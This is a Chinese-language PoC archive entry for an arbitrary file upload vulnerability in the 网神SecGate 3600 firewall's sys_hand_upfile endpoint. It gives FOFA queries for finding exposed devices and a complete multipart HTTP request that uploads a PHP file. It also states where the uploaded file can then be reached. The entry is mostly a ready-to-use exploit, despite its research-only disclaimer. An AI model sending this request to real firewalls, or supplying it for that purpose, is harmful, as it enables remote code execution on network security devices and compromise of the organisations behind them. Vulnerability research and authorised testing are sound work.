---
title: 网神SecGate 3600 防火墙sys_hand_upfile 任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 网神SecGate 3600
published: '2024-01-23'
poc: Public
language: http
source: https://github.com/wy876/POC/assets/139549762/6ba66f9f-affd-4600-ac29-2cfe98502b45)
biupoc_url: https://poc.biu.life/ti/RJz2BkqDJHOw-1f9YN7hp0J8GFMgECW_ZfHycacpFO9Wk3ogR6ldc8SKmiuCSS-q0B8QCd-7V0JP3aJcz0tW4qui3sQybR5mkAvv2Z_L6_7483Dd1ReqO_2o-4Bamdk
references:
- https://www.ddpoc.com/DVB-2024-6012.html
---

# 网神SecGate 3600 防火墙sys_hand_upfile 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RJz2BkqDJHOw-1f9YN7hp0J8GFMgECW_ZfHycacpFO9Wk3ogR6ldc8SKmiuCSS-q0B8QCd-7V0JP3aJcz0tW4qui3sQybR5mkAvv2Z_L6_7483Dd1ReqO_2o-4Bamdk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：网神SecGate 3600
- **收录日期**：2024-01-23
- **PoC 状态**：Public

## 描述

网神 SecGate 3600 防火墙 sys_hand_upfile 存在任意文件上传漏洞，攻击者可构造特殊 HTTP请求上传任意文件获取服务器权限，执行恶意命令等。

## PoC

```http
## 网神SecGate 3600 防火墙sys_hand_upfile 任意文件上传漏洞



 网神 SecGate 3600 防火墙 sys_hand_upfile 存在任意文件上传漏洞，攻击者可构造特殊 HTTP 请求上传任意文件获取服务器权限，执行恶意命令等。



 ## fofa

 ```

body="./images/lsec/login/loading.gif"

title="网神SecGate 3600防火墙"

```



## poc

```

POST /?g=sys_hand_upfile HTTP/1.1

Host: 127.0.0.1

User-Agent: Mozilla/5.0 (compatible; MSIE 6.0; Windows 98; Trident/3.0)

Content-Length: 244

Accept: */*

Accept-Encoding: gzip, deflate, br

Connection: keep-alive

Content-Type: multipart/form-data; boundary=gttd4i4aadwh9lmlp1ez

 

--gttd4i4aadwh9lmlp1ez

Content-Disposition: form-data; name="upfile"; filename="ceshi.php"

 

<?php echo md5('666');unlink(__FILE__);?>

--gttd4i4aadwh9lmlp1ez

Content-Disposition: form-data; name="submit_post"

 

sys_hand_upfile

--gttd4i4aadwh9lmlp1ez--

```



![image](https://github.com/wy876/POC/assets/139549762/6ba66f9f-affd-4600-ac29-2cfe98502b45)



访问文件路径

http//127.0.0.1/attachements/ceshi.php
```

独立文件：[`pocs/2024/2024_网神secgate-3600-防火墙sys-hand-upfile-任意文件上传漏洞.http`](../../pocs/2024/2024_网神secgate-3600-防火墙sys-hand-upfile-任意文件上传漏洞.http)


## 参考链接

- 来源：https://github.com/wy876/POC/assets/139549762/6ba66f9f-affd-4600-ac29-2cfe98502b45)
- https://www.ddpoc.com/DVB-2024-6012.html
